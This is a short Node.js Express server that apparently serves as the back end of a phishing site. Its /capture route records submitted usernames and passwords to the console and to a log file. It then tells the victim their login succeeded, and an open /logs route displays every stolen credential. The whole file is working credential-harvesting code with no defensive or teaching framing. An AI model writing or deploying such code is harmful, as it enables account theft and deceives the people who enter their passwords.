const express = require('express');
const path = require('path');
const fs = require('fs');
const app = express();

// Middleware to parse form data
app.use(express.urlencoded({ extended: true }));
app.use(express.json());

// Serve static files from the 'public' directory
app.use(express.static(path.join(__dirname, 'public')));

// Capture Endpoint
app.post('/capture', (req, res) => {
    const { username, password, ...metadata } = req.body;
    
    // Log to console (visible in Railway logs)
    console.log('=== CREDENTIAL CAPTURED ===');
    console.log(`Username: ${username}`);
    console.log(`Password: ${password}`);
    console.log(`Other Data:`, metadata);
    console.log('==========================');

    // Save to a file for persistence
    const logEntry = {
        timestamp: new Date().toISOString(),
        username,
        password,
        metadata
    };
    
    // Append to a log file
    fs.appendFileSync('captured_credentials.log', JSON.stringify(logEntry) + '\n');

    // Respond to the client
    res.send('<h2>Credentials Submitted!</h2><p>Your login was successful.</p>');
});

// Start server
const PORT = process.env.PORT || 3000;
app.listen(PORT, '0.0.0.0', () => {
    console.log(`Server is running on port ${PORT}`);
});
app.get('/logs', (req, res) => {
    fs.readFile('captured_credentials.log', 'utf8', (err, data) => {
        if (err) {
            res.send('No logs yet.');
        } else {
            res.send(data);
        }
    });
});